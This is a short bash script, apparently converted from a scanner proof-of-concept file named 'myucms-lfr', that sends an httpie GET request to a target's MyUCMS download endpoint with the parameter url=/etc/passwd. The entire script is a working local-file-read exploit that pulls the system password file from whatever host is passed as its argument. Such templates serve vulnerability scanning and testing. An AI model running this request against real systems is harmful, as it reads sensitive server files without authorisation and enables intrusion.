#!/bin/bash
# Converted from pocs\myucms-lfr.yml


echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe GET "$1/index.php/bbs/index/download?url=/etc/passwd&name=1.txt&local=1"
